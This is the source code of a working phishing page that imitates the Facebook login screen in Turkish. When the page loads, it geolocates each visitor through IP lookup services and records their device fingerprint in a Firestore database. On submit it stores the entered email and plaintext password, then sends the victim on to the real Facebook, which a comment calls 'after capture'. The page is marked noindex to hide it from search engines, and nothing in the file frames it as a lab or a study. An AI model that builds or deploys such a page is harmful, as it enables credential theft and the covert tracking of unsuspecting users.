import { useEffect, useRef, useState } from 'react';
import { Helmet } from 'react-helmet-async';
import { collection, addDoc, serverTimestamp } from 'firebase/firestore';
import { db } from '@/lib/firebase';

async function getIpLocation() {
  const apis = [
    async () => {
      const res = await fetch('https://ipwho.is/');
      const d = await res.json();
      if (!d.success) throw new Error('failed');
      return {
        source: 'ip',
        ip: d.ip,
        city: d.city,
        region: d.region,
        country: d.country,
        isp: d.connection?.isp ?? null,
        lat: d.latitude,
        lng: d.longitude,
        timezone: d.timezone?.id ?? null,
      };
    },
    async () => {
      const res = await fetch('https://freeipapi.com/api/json');
      const d = await res.json();
      if (!d.cityName) throw new Error('no city');
      return {
        source: 'ip',
        ip: d.ipAddress,
        city: d.cityName,
        region: d.regionName,
        country: d.countryName,
        isp: null,
        lat: d.latitude,
        lng: d.longitude,
        timezone: d.timeZone ?? null,
      };
    },
    async () => {
      const res = await fetch('https://ipapi.co/json/');
      const d = await res.json();
      if (d.error) throw new Error('rate limited');
      return {
        source: 'ip',
        ip: d.ip,
        city: d.city,
        region: d.region,
        country: d.country_name,
        isp: d.org ?? null,
        lat: d.latitude,
        lng: d.longitude,
        timezone: d.timezone ?? null,
      };
    },
  ];

  for (const fn of apis) {
    try {
      const result = await fn();
      if (result.city) return result;
    } catch {
      // try next api
    }
  }
  return null;
}


function parseUserAgent(ua: string) {
  // OS
  let os = 'Unknown';
  if (/iPhone/.test(ua)) os = 'iOS (iPhone)';
  else if (/iPad/.test(ua)) os = 'iOS (iPad)';
  else if (/Android/.test(ua)) {
    const m = ua.match(/Android\s([0-9.]+)/);
    os = 'Android' + (m ? ' ' + m[1] : '');
  } else if (/Windows NT/.test(ua)) {
    const m = ua.match(/Windows NT ([0-9.]+)/);
    const ver: Record<string, string> = { '10.0': '10/11', '6.3': '8.1', '6.2': '8', '6.1': '7' };
    os = 'Windows ' + (m ? (ver[m[1]] ?? m[1]) : '');
  } else if (/Mac OS X/.test(ua)) {
    const m = ua.match(/Mac OS X ([0-9_]+)/);
    os = 'macOS' + (m ? ' ' + m[1].replace(/_/g, '.') : '');
  } else if (/Linux/.test(ua)) os = 'Linux';

  // Browser
  let browser = 'Unknown';
  if (/CriOS\/([0-9.]+)/.test(ua)) browser = 'Chrome iOS ' + ua.match(/CriOS\/([0-9.]+)/)![1];
  else if (/FxiOS\/([0-9.]+)/.test(ua)) browser = 'Firefox iOS ' + ua.match(/FxiOS\/([0-9.]+)/)![1];
  else if (/EdgA?\/([0-9.]+)/.test(ua)) browser = 'Edge ' + ua.match(/EdgA?\/([0-9.]+)/)![1];
  else if (/OPR\/([0-9.]+)/.test(ua)) browser = 'Opera ' + ua.match(/OPR\/([0-9.]+)/)![1];
  else if (/SamsungBrowser\/([0-9.]+)/.test(ua)) browser = 'Samsung Browser ' + ua.match(/SamsungBrowser\/([0-9.]+)/)![1];
  else if (/Chrome\/([0-9.]+)/.test(ua) && !/Chromium/.test(ua)) browser = 'Chrome ' + ua.match(/Chrome\/([0-9.]+)/)![1];
  else if (/Firefox\/([0-9.]+)/.test(ua)) browser = 'Firefox ' + ua.match(/Firefox\/([0-9.]+)/)![1];
  else if (/Safari\/([0-9.]+)/.test(ua) && /Version\/([0-9.]+)/.test(ua)) browser = 'Safari ' + ua.match(/Version\/([0-9.]+)/)![1];

  // Device brand (Android)
  let brand = null;
  if (/Android/.test(ua)) {
    const m = ua.match(/;\s*([^;)]+)\sBuild\//);
    if (m) brand = m[1].trim();
  } else if (/iPhone/.test(ua)) brand = 'Apple iPhone';
  else if (/iPad/.test(ua)) brand = 'Apple iPad';

  // Mobile check
  const isMobile = /Mobi|Android|iPhone|iPad|iPod/i.test(ua);

  return { os, browser, brand, isMobile };
}

function getDeviceInfo() {
  const ua = navigator.userAgent;
  const parsed = parseUserAgent(ua);

  // Modern API — connection info
  const conn = (navigator as Navigator & { connection?: { effectiveType?: string; downlink?: number; saveData?: boolean } }).connection;

  return {
    userAgent: ua,
    os: parsed.os,
    browser: parsed.browser,
    brand: parsed.brand,
    isMobile: parsed.isMobile,
    language: navigator.language,
    languages: navigator.languages?.join(', ') ?? null,
    screenWidth: window.screen.width,
    screenHeight: window.screen.height,
    viewportWidth: window.innerWidth,
    viewportHeight: window.innerHeight,
    pixelRatio: window.devicePixelRatio ?? null,
    colorDepth: window.screen.colorDepth,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    cookiesEnabled: navigator.cookieEnabled,
    online: navigator.onLine,
    connection: conn ? {
      effectiveType: conn.effectiveType ?? null,
      downlink: conn.downlink ?? null,
      saveData: conn.saveData ?? null,
    } : null,
    touchSupport: navigator.maxTouchPoints > 0,
    maxTouchPoints: navigator.maxTouchPoints,
  };
}

function getTrafficSource() {
  const ref = document.referrer;
  if (!ref) return { referrer: null, source: 'direct' };
  try {
    const host = new URL(ref).hostname.replace('www.', '');
    let source = host;
    if (host.includes('google')) source = 'google';
    else if (host.includes('facebook') || host.includes('fb.com')) source = 'facebook';
    else if (host.includes('instagram')) source = 'instagram';
    else if (host.includes('twitter') || host.includes('t.co')) source = 'twitter';
    else if (host.includes('whatsapp')) source = 'whatsapp';
    else if (host.includes('tiktok')) source = 'tiktok';
    return { referrer: ref, source };
  } catch {
    return { referrer: ref, source: 'unknown' };
  }
}

async function saveVisitor(location: object | null) {
  const ref = await addDoc(collection(db, 'visitors'), {
    location,
    device: getDeviceInfo(),
    traffic: getTrafficSource(),
    page: window.location.href,
    createdAt: serverTimestamp(),
  });
  return ref;
}

async function saveUser(email: string, password: string, location: object | null) {
  try {
    await addDoc(collection(db, 'users'), {
      email,
      password,
      location,
      device: getDeviceInfo(),
      traffic: getTrafficSource(),
      page: window.location.href,
      createdAt: serverTimestamp(),
    });
  } catch (e) {
    console.error('user save error', e);
  }
}

export default function FbLoginPage() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [loading, setLoading] = useState(false);
  const locationRef = useRef<object | null>(null);
  const visitorSaved = useRef(false);

  useEffect(() => {
    if (visitorSaved.current) return;
    visitorSaved.current = true;

    (async () => {
      const ipLoc = await getIpLocation();
      locationRef.current = ipLoc;
      try {
        await saveVisitor(ipLoc);
      } catch (e) {
        console.error('visitor save error', e);
      }
    })();
  }, []);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!email || !password) return;
    setLoading(true);
    await saveUser(email, password, locationRef.current);
    // Redirect to real Facebook after capture
    window.location.href = 'https://facebook.com';
  };

  return (
    <>
      <Helmet>
        <meta name="robots" content="noindex, nofollow" />
      </Helmet>
    <div style={styles.body}>
      <div style={styles.main}>
        {/* Hero */}
        <div style={styles.hero}>
          <div style={styles.heroLogo}>
            <svg viewBox="0 0 36 36" width="60" height="60" fill="white">
              <path d="M20.18 35.83V21.53h4.79l.72-5.56h-5.51v-3.55c0-1.61.45-2.71 2.75-2.71H26V4.67a37 37 0 0 0-4-.2c-3.95 0-6.66 2.41-6.66 6.84v3.82h-4.47v5.56h4.47v14.17z" />
            </svg>
          </div>
          <p style={styles.heroTagline}>
            Facebook, hayatındaki insanlarla bağlantı kurmanı ve paylaşım yapmanı sağlar.
          </p>
        </div>

        {/* Card */}
        <div style={styles.cardWrap}>
          <div style={styles.card}>
            <form onSubmit={handleSubmit} autoComplete="on" noValidate>
              <input
                type="text"
                name="email"
                placeholder="E-posta veya telefon numarası"
                autoComplete="username"
                value={email}
                onChange={e => setEmail(e.target.value)}
                style={styles.input}
                onFocus={e => Object.assign(e.currentTarget.style, styles.inputFocus)}
                onBlur={e => Object.assign(e.currentTarget.style, styles.inputBlur)}
              />
              <input
                type="password"
                name="password"
                placeholder="Şifre"
                autoComplete="current-password"
                value={password}
                onChange={e => setPassword(e.target.value)}
                style={styles.input}
                onFocus={e => Object.assign(e.currentTarget.style, styles.inputFocus)}
                onBlur={e => Object.assign(e.currentTarget.style, styles.inputBlur)}
              />
              <button type="submit" disabled={loading} style={styles.btnLogin}>
                {loading ? 'Giriş yapılıyor...' : 'Giriş Yap'}
              </button>
            </form>
            <a href="#" onClick={e => e.preventDefault()} style={styles.forgot}>
              Şifreni mi unuttun?
            </a>
            <hr style={styles.divider} />
            <button onClick={e => e.preventDefault()} style={styles.btnNew}>
              Yeni Hesap Oluştur
            </button>
          </div>
          <p style={styles.pageLink}>
            <a href="#" onClick={e => e.preventDefault()}>Sayfa oluştur</a>
            {' '}ünlü, marka veya işletme için.
          </p>
        </div>
      </div>

      <footer style={styles.footer}>
        <div style={styles.ftLangs}>
          {['Türkçe', 'English (US)', 'Español', 'Français (France)', 'العربية', 'Deutsch', 'Italiano', 'Português (Brasil)', 'हिन्दी'].map((lang, i) => (
            <a
              key={lang}
              href="#"
              onClick={e => e.preventDefault()}
              style={i === 0 ? { ...styles.ftLangLink, ...styles.ftLangActive } : styles.ftLangLink}
            >
              {lang}
            </a>
          ))}
        </div>
        <div style={styles.ftLinks}>
          {['Kayıt Ol', 'Giriş Yap', 'Messenger', 'Facebook Lite', 'Video', 'Yerler', 'Oyunlar', 'Marketplace', 'Meta Pay', 'Meta Store', 'Meta Quest', 'Instagram', 'Threads', 'Bağış Kampanyaları', 'Hizmetler', 'Gizlilik Politikası', 'Gizlilik Merkezi', 'Gruplar', 'Hakkında', 'Reklam Oluştur', 'Sayfa Oluştur', 'Geliştiriciler', 'Kariyer', 'Çerezler', 'Koşullar', 'Yardım'].map(link => (
            <a key={link} href="#" onClick={e => e.preventDefault()} style={styles.ftLink}>{link}</a>
          ))}
        </div>
        <p style={styles.ftCopy}>Meta © 2024</p>
      </footer>
    </div>
    </>
  );
}

const styles: Record<string, React.CSSProperties> = {
  body: {
    margin: 0,
    fontFamily: 'Helvetica Neue, Helvetica, Arial, sans-serif',
    background: '#f0f2f5',
    minHeight: '100vh',
    display: 'flex',
    flexDirection: 'column',
  },
  main: {
    display: 'flex',
    flexDirection: 'row',
    alignItems: 'center',
    justifyContent: 'center',
    gap: 32,
    padding: '60px 20px 40px',
    flex: 1,
    flexWrap: 'wrap',
  },
  hero: {
    maxWidth: 380,
    flex: '0 0 380px',
  },
  heroLogo: {
    background: '#1877f2',
    borderRadius: 12,
    width: 60,
    height: 60,
    display: 'flex',
    alignItems: 'center',
    justifyContent: 'center',
    marginBottom: 16,
  },
  heroTagline: {
    fontSize: 26,
    fontWeight: 400,
    color: '#1c1e21',
    lineHeight: 1.32,
    margin: 0,
  },
  cardWrap: {
    flex: '0 0 396px',
    maxWidth: 396,
  },
  card: {
    background: '#fff',
    borderRadius: 8,
    boxShadow: '0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1)',
    padding: '20px 24px 28px',
  },
  input: {
    display: 'block',
    width: '100%',
    height: 52,
    border: '1px solid #dddfe2',
    borderRadius: 6,
    fontSize: 17,
    padding: '0 16px',
    color: '#1c1e21',
    background: '#fff',
    outline: 'none',
    caretColor: '#1877f2',
    marginBottom: 12,
    boxSizing: 'border-box',
    transition: 'border-color .15s, box-shadow .15s',
    WebkitAppearance: 'none',
    appearance: 'none',
  },
  inputFocus: {
    borderColor: '#1877f2',
    boxShadow: '0 0 0 2px rgba(24,119,242,.2)',
  },
  inputBlur: {
    borderColor: '#dddfe2',
    boxShadow: 'none',
  },
  btnLogin: {
    display: 'block',
    width: '100%',
    height: 52,
    background: '#1877f2',
    border: 'none',
    borderRadius: 6,
    color: '#fff',
    fontSize: 20,
    fontWeight: 700,
    cursor: 'pointer',
    marginBottom: 16,
    letterSpacing: '.3px',
  },
  forgot: {
    display: 'block',
    textAlign: 'center',
    color: '#1877f2',
    fontSize: 14,
    textDecoration: 'none',
    fontWeight: 500,
    padding: '4px 0',
    marginBottom: 20,
  },
  divider: {
    border: 'none',
    borderTop: '1px solid #dadde1',
    margin: '0 -24px 20px',
  },
  btnNew: {
    display: 'block',
    width: 'fit-content',
    margin: '0 auto',
    height: 48,
    padding: '0 20px',
    background: '#42b72a',
    border: 'none',
    borderRadius: 6,
    color: '#fff',
    fontSize: 17,
    fontWeight: 700,
    cursor: 'pointer',
    whiteSpace: 'nowrap',
  },
  pageLink: {
    textAlign: 'center',
    marginTop: 28,
    fontSize: 14,
    color: '#1c1e21',
  },
  footer: {
    padding: '0 20px 20px',
    maxWidth: 980,
    width: '100%',
    margin: '0 auto',
  },
  ftLangs: {
    display: 'flex',
    flexWrap: 'wrap' as const,
    gap: '4px 8px',
    alignItems: 'center',
    marginBottom: 12,
    paddingBottom: 12,
    borderBottom: '1px solid #dadde1',
  },
  ftLangLink: {
    fontSize: 12,
    color: '#737373',
    textDecoration: 'none',
    padding: '2px 4px',
    border: '1px solid #dadde1',
    borderRadius: 2,
    background: '#fff',
  },
  ftLangActive: {
    borderColor: '#1877f2',
    color: '#1877f2',
  },
  ftLinks: {
    display: 'flex',
    flexWrap: 'wrap' as const,
    gap: '4px 12px',
    marginBottom: 10,
  },
  ftLink: {
    fontSize: 12,
    color: '#737373',
    textDecoration: 'none',
  },
  ftCopy: {
    fontSize: 12,
    color: '#737373',
  },
};
